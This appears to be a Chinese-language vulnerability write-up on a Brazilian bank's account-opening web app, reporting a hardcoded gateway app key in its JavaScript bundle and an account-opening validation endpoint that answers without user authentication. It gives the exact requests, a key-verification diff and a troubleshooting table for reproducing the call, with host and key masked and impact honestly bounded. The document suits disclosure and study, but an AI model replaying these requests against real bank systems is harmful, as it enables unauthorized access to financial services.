# abrasuaconta 开户 SPA：gw-app-key 泄露 + 匿名可达开户 BFF

## 来源（bundle 静态逆向）
`https://abrasuaconta.<bank>.com/` 的 Angular `main.js`（模块 5312/8170）明文：
- `cpfEndpoint:"https://esbapi.<bank>.com/bff-mob-opening-current-account/v1/validation"`
- 硬编码 `gw-app-key:<REDACTED>`
- origin / step 枚举常量

## 验证 key 真实存在（两态差分）
```
GET https://esbapi.<bank>.com/<any-gw-route>?gw-app-key=zzznotexist9f2a
→ 404 {"message":"GWAppKey file not found"}

GET https://esbapi.<bank>.com/<any-gw-route>?gw-app-key=<LEAKED_KEY>
→ 非 404（正常业务分档）
```
→ key 在网关注册，且 per-key ACL 放行 `POST /bff-mob-opening-current-account/v1/validation`。

## 核心请求（无用户认证/JWT）
```
POST /bff-mob-opening-current-account/v1/validation HTTP/1.1
Host: esbapi.<bank>.com
Content-Type: application/json

{"cpf":"<11位CPF>","origin":"<bundle值>","step":"<bundle值>"}

HTTP/1.1 200
{"idflow":1,"hashId":"<32hex>","flowEnabled":true}
```

## 判据
1. 无 Authorization/JWT/Cookie 得 200 业务 JSON；
2. `hashId` 确定性：同 CPF 稳定、不同 CPF 不同；为服务端盐化伪随机，不是明文 MD5/SHA1；
3. `idflow` 为流程分支（前端映射 3=isAccountHolder、4=haveRestrictive）。

## 边界（如实）
用 6 个校验位合法随机 CPF、错校验位 CPF、全零 CPF 实测 `idflow` 恒为 1，
未返回任何 PII，也未证实对真实客户存在「已开户/受限」差分。
→ 影响限于：生产网关凭据泄露 + 未授权访问开户 BFF + 按 CPF 的稳定标识披露。

## 失败排查
| 现象 | 原因 |
|---|---|
| 404 GWAppKey file not found | key 轮换/失效 |
| 403 | 该 key 的 ACL 不含此路由 |
| 400 | body 字段名或 step 枚举不对，从 bundle 调用代码抄 |
| 200 但字段不同 | 契约版本变化 |